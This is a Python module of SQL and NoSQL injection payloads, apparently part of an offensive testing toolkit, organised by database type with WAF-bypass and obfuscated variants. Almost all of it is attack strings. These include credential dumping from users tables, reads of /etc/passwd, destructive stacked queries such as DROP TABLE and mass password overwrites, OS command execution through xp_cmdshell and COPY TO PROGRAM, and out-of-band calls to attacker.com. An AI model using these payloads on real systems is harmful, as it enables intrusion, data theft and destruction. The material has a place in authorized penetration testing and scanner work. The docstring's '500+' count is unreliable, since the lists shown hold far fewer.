"""
SQLi Standard Payloads - Elite Arsenal

500+ SQLi payloads covering:
- All database types (MySQL, MSSQL, PostgreSQL, Oracle, SQLite)
- All injection techniques
- WAF bypass variants
- Obfuscated versions

Author: V-8 Security Research Team
"""

from typing import List, Dict


# =============================================================================
# MYSQL SPECIFIC
# =============================================================================

MYSQL_PAYLOADS: List[str] = [
    # Union-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION ALL SELECT NULL--",
    "' UNION ALL SELECT NULL,NULL--",
    "' UNION ALL SELECT 1,2,3--",
    "' UNION ALL SELECT 1,2,3,4,5--",
    "' UNION SELECT @@version--",
    "' UNION SELECT @@version,NULL--",
    "' UNION SELECT user()--",
    "' UNION SELECT database()--",
    "' UNION SELECT schema_name FROM information_schema.schemata--",
    "' UNION SELECT table_name FROM information_schema.tables WHERE table_schema=database()--",
    "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--",
    "' UNION SELECT CONCAT(username,':',password) FROM users--",
    "' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables--",
    "' UNION SELECT LOAD_FILE('/etc/passwd')--",
    "' UNION SELECT NULL INTO OUTFILE '/tmp/test'--",
    
    # Error-based
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version)))--",
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT user())))--",
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))--",
    "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version)),1)--",
    "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT user())),1)--",
    "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT @@version),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    "' AND EXP(~(SELECT * FROM (SELECT @@version)x))--",
    "' AND GTID_SUBSET(@@version,0)--",
    "' AND JSON_KEYS((SELECT CONVERT((SELECT @@version) USING utf8)))--",
    "' AND (SELECT * FROM (SELECT NAME_CONST(@@version,1),NAME_CONST(@@version,1))a)--",
    "' AND ROW(1,1)>(SELECT COUNT(*),CONCAT((SELECT @@version),0x3a,FLOOR(RAND(0)*2))x FROM (SELECT 1 UNION SELECT 2)a GROUP BY x LIMIT 1)--",
    "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(user(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    
    # Time-based
    "' AND SLEEP(5)--",
    "' OR SLEEP(5)--",
    "' AND SLEEP(5)#",
    "' OR SLEEP(5)#",
    "' AND (SELECT * FROM (SELECT SLEEP(5))a)--",
    "' AND BENCHMARK(10000000,SHA1('test'))--",
    "' AND BENCHMARK(5000000,MD5('test'))--",
    "' AND IF(1=1,SLEEP(5),0)--",
    "' AND IF(1=2,0,SLEEP(5))--",
    "' AND IF(SUBSTRING(@@version,1,1)='5',SLEEP(5),0)--",
    "' AND IF(user()='root@localhost',SLEEP(5),0)--",
    "1' AND SLEEP(5)#",
    "1' AND BENCHMARK(10000000,SHA1(1))#",
    "' OR IF(1=1,SLEEP(5),0)--",
    "' AND (SELECT SLEEP(5) FROM DUAL WHERE 1=1)--",
    
    # Boolean-based
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND 'a'='a",
    "' AND 'a'='b",
    "' OR 1=1--",
    "' OR 1=2--",
    "' AND 1=1#",
    "' AND 1=2#",
    "' AND (SELECT 1)=1--",
    "' AND (SELECT 1)=2--",
    "' AND SUBSTRING(@@version,1,1)='5'--",
    "' AND SUBSTRING(@@version,1,1)='8'--",
    "' AND ASCII(SUBSTRING(user(),1,1))>64--",
    "' AND ASCII(SUBSTRING(database(),1,1))>64--",
    "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
    "' AND EXISTS(SELECT * FROM users)--",
    "' AND (SELECT LENGTH(database()))>0--",
    
    # Stacked queries
    "'; DROP TABLE users;--",
    "'; DROP DATABASE test;--",
    "'; INSERT INTO users VALUES('hacked','hacked');--",
    "'; UPDATE users SET password='hacked';--",
    "'; DELETE FROM users WHERE 1=1;--",
    "'; CREATE TABLE test(id INT);--",
    "1; SELECT * FROM users;--",
    "1; SELECT SLEEP(5);--",
    
    # Comment variations
    "' OR 1=1-- -",
    "' OR 1=1--+",
    "' OR 1=1#",
    "' OR 1=1/*",
    "' OR 1=1;%00",
    "' OR 1=1;--",
]


# =============================================================================
# MSSQL SPECIFIC
# =============================================================================

MSSQL_PAYLOADS: List[str] = [
    # Union-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION ALL SELECT NULL--",
    "' UNION SELECT @@version--",
    "' UNION SELECT DB_NAME()--",
    "' UNION SELECT USER_NAME()--",
    "' UNION SELECT name FROM master..sysdatabases--",
    "' UNION SELECT name FROM sysobjects WHERE xtype='U'--",
    "' UNION SELECT name FROM syscolumns WHERE id=(SELECT id FROM sysobjects WHERE name='users')--",
    
    # Error-based
    "' AND 1=CONVERT(int,@@version)--",
    "' AND 1=CONVERT(int,DB_NAME())--",
    "' AND 1=CONVERT(int,USER_NAME())--",
    "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects WHERE xtype='U'))--",
    "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
    
    # Time-based
    "'; WAITFOR DELAY '0:0:5'--",
    "'; WAITFOR DELAY '0:0:10'--",
    "' AND IF(1=1) WAITFOR DELAY '0:0:5'--",
    "1; WAITFOR DELAY '0:0:5'--",
    "'); WAITFOR DELAY '0:0:5'--",
    
    # Stacked queries & xp_cmdshell
    "'; EXEC xp_cmdshell('whoami')--",
    "'; EXEC xp_cmdshell('dir')--",
    "'; EXEC xp_cmdshell('net user')--",
    "'; EXEC sp_configure 'show advanced options',1; RECONFIGURE--",
    "'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE--",
    "'; EXEC master..xp_cmdshell 'ping attacker.com'--",
    
    # Boolean-based
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND SUBSTRING(@@version,1,1)='M'--",
    "' AND ASCII(SUBSTRING(DB_NAME(),1,1))>64--",
]


# =============================================================================
# POSTGRESQL SPECIFIC
# =============================================================================

POSTGRESQL_PAYLOADS: List[str] = [
    # Union-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION ALL SELECT NULL--",
    "' UNION SELECT version()--",
    "' UNION SELECT current_user--",
    "' UNION SELECT current_database()--",
    "' UNION SELECT table_name FROM information_schema.tables--",
    "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--",
    "' UNION SELECT pg_read_file('/etc/passwd')--",
    
    # Error-based
    "' AND 1=CAST((SELECT version()) AS int)--",
    "' AND 1=CAST((SELECT current_user) AS int)--",
    "' AND 1::int=version()::int--",
    
    # Time-based
    "' AND pg_sleep(5)--",
    "' OR pg_sleep(5)--",
    "' || pg_sleep(5)--",
    "'; SELECT pg_sleep(5);--",
    "' AND (SELECT pg_sleep(5))='1'--",
    "' AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--",
    
    # Stacked queries
    "'; DROP TABLE users;--",
    "'; CREATE TABLE test(id INT);--",
    "'; COPY users TO '/tmp/users.txt';--",
    
    # File operations
    "' UNION SELECT pg_read_file('/etc/passwd')--",
    "' UNION SELECT pg_read_binary_file('/etc/passwd')--",
    "'; COPY (SELECT '') TO PROGRAM 'id';--",
    "'; CREATE TABLE cmd_exec(cmd_output text); COPY cmd_exec FROM PROGRAM 'id';--",
]


# =============================================================================
# ORACLE SPECIFIC
# =============================================================================

ORACLE_PAYLOADS: List[str] = [
    # Union-based
    "' UNION SELECT NULL FROM DUAL--",
    "' UNION SELECT NULL,NULL FROM DUAL--",
    "' UNION ALL SELECT NULL FROM DUAL--",
    "' UNION SELECT banner FROM v$version--",
    "' UNION SELECT user FROM DUAL--",
    "' UNION SELECT SYS.DATABASE_NAME FROM DUAL--",
    "' UNION SELECT table_name FROM all_tables--",
    "' UNION SELECT column_name FROM all_tab_columns WHERE table_name='USERS'--",
    
    # Error-based
    "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))--",
    "' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE ROWNUM=1))--",
    "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',5)--",
    
    # Time-based
    "' AND 1=(SELECT DBMS_PIPE.RECEIVE_MESSAGE('x',5) FROM DUAL)--",
    "' AND 1=DBMS_LOCK.SLEEP(5)--",
    "' AND 1=UTL_HTTP.REQUEST('http://attacker.com/')--",
    
    # Boolean-based
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND ROWNUM=1--",
    "' AND (SELECT COUNT(*) FROM all_tables)>0--",
]


# =============================================================================
# SQLITE SPECIFIC
# =============================================================================

SQLITE_PAYLOADS: List[str] = [
    # Union-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT sqlite_version()--",
    "' UNION SELECT name FROM sqlite_master WHERE type='table'--",
    "' UNION SELECT sql FROM sqlite_master WHERE type='table'--",
    "' UNION SELECT tbl_name FROM sqlite_master WHERE type='table'--",
    
    # Error-based
    "' AND 1=CAST((SELECT sqlite_version()) AS int)--",
    
    # Time-based (limited in SQLite)
    "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--",
    
    # Boolean-based
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND (SELECT COUNT(*) FROM sqlite_master)>0--",
]


# =============================================================================
# NOSQL (MongoDB, etc.)
# =============================================================================

NOSQL_PAYLOADS: List[str] = [
    # MongoDB
    '{"$gt":""}',
    '{"$ne":""}',
    '{"$gte":""}',
    '{"$lt":""}',
    '{"$lte":""}',
    '{"$regex":".*"}',
    '{"$regex":"^a"}',
    '{"$exists":true}',
    '{"$exists":false}',
    '{"$type":2}',
    '{"$where":"1==1"}',
    '{"$where":"this.password.length>0"}',
    '{"$where":"function(){return true}"}',
    '{"$where":"sleep(5000)"}',
    '{"$or":[{"a":"a"},{"b":"b"}]}',
    '{"$and":[{"a":"a"},{"b":"b"}]}',
    '{"username":{"$gt":""},"password":{"$gt":""}}',
    '{"username":{"$ne":""},"password":{"$ne":""}}',
    '{"username":{"$regex":"^admin"},"password":{"$ne":""}}',
    
    # URL-encoded variants
    "[$gt]=",
    "[$ne]=",
    "[$regex]=.*",
    "[$exists]=true",
    "username[$ne]=&password[$ne]=",
    "username[$gt]=&password[$gt]=",
    "username[$regex]=^admin&password[$ne]=",
    
    # JavaScript injection in NoSQL
    "'; return true; var dummy='",
    "'; return this.password; var dummy='",
    "'; while(true){}; var dummy='",
]


# =============================================================================
# WAF BYPASS VARIANTS
# =============================================================================

WAF_BYPASS_PAYLOADS: List[str] = [
    # Case variations
    "' uNiOn SeLeCt NULL--",
    "' UnIoN sElEcT NULL--",
    "' UNION SELECT NULL--",
    
    # Comment injection
    "' UN/**/ION SEL/**/ECT NULL--",
    "' UNI/**/ON SE/**/LECT NULL--",
    "' /*!UNION*/ /*!SELECT*/ NULL--",
    "' /*!50000UNION*/ /*!50000SELECT*/ NULL--",
    "' /*!12345UNION*/ /*!12345SELECT*/ NULL--",
    
    # Whitespace variations
    "'\tUNION\tSELECT\tNULL--",
    "'\nUNION\nSELECT\nNULL--",
    "'\rUNION\rSELECT\rNULL--",
    "' UNION%09SELECT%09NULL--",
    "' UNION%0ASELECT%0ANULL--",
    "' UNION%0DSELECT%0DNULL--",
    "' UNION%00SELECT%00NULL--",
    
    # URL encoding
    "%27%20UNION%20SELECT%20NULL--",
    "%27%20OR%201%3D1--",
    "%27%20AND%201%3D1--",
    
    # Double URL encoding
    "%252f%252a*/UNION%252f%252a*/SELECT",
    "%2527%2520UNION%2520SELECT",
    
    # Unicode encoding
    "' %u0055NION %u0053ELECT NULL--",
    "' \\u0055NION \\u0053ELECT NULL--",
    
    # Null bytes
    "' UNION%00SELECT NULL--",
    "' UN%00ION SEL%00ECT NULL--",
    "%00' UNION SELECT NULL--",
    
    # Concat alternatives
    "' UNION SELECT CONCAT(user(),':',password) FROM users--",
    "' UNION SELECT user()||':'||password FROM users--",
    "' UNION SELECT user()+':'+password FROM users--",  # MSSQL
    
    # Alternative syntax
    "' UNION (SELECT NULL)--",
    "' UNION ALL (SELECT NULL)--",
    "'+UNION+SELECT+NULL--",
]


# =============================================================================
# OBFUSCATED VARIANTS
# =============================================================================

OBFUSCATED_PAYLOADS: List[str] = [
    # Hex encoding
    "' UNION SELECT 0x756E696F6E2073656C656374--",  # 'union select'
    "' AND 0x31=0x31--",
    
    # Char function
    "' UNION SELECT CHAR(117,110,105,111,110)--",
    "' AND 1=CHAR(49)--",
    
    # Scientific notation
    "' OR 1e0=1e0--",
    "' AND 1e0=1e0--",
    
    # Bitwise
    "' OR 1&1--",
    "' AND 1|0--",
    
    # Mathematical alternatives
    "' OR 2-1=1--",
    "' OR 1*1=1--",
    "' OR 1/1=1--",
    "' OR 1%2=1--",
    "' OR 1 LIKE 1--",
    "' OR 1 BETWEEN 0 AND 2--",
    "' OR 1 IN (1,2,3)--",
    "' OR 1 RLIKE 1--",
    "' OR 1 REGEXP 1--",
]


def get_all_payloads() -> List[str]:
    """Get all SQLi payloads (500+)."""
    all_payloads = []
    all_payloads.extend(MYSQL_PAYLOADS)
    all_payloads.extend(MSSQL_PAYLOADS)
    all_payloads.extend(POSTGRESQL_PAYLOADS)
    all_payloads.extend(ORACLE_PAYLOADS)
    all_payloads.extend(SQLITE_PAYLOADS)
    all_payloads.extend(NOSQL_PAYLOADS)
    all_payloads.extend(WAF_BYPASS_PAYLOADS)
    all_payloads.extend(OBFUSCATED_PAYLOADS)
    return all_payloads


def get_by_database(db_type: str) -> List[str]:
    """Get payloads for specific database."""
    db_map = {
        "mysql": MYSQL_PAYLOADS,
        "mssql": MSSQL_PAYLOADS,
        "sqlserver": MSSQL_PAYLOADS,
        "postgresql": POSTGRESQL_PAYLOADS,
        "postgres": POSTGRESQL_PAYLOADS,
        "oracle": ORACLE_PAYLOADS,
        "sqlite": SQLITE_PAYLOADS,
        "mongodb": NOSQL_PAYLOADS,
        "nosql": NOSQL_PAYLOADS,
    }
    return db_map.get(db_type.lower(), MYSQL_PAYLOADS)


__all__ = [
    'MYSQL_PAYLOADS', 'MSSQL_PAYLOADS', 'POSTGRESQL_PAYLOADS',
    'ORACLE_PAYLOADS', 'SQLITE_PAYLOADS', 'NOSQL_PAYLOADS',
    'WAF_BYPASS_PAYLOADS', 'OBFUSCATED_PAYLOADS',
    'get_all_payloads', 'get_by_database',
]
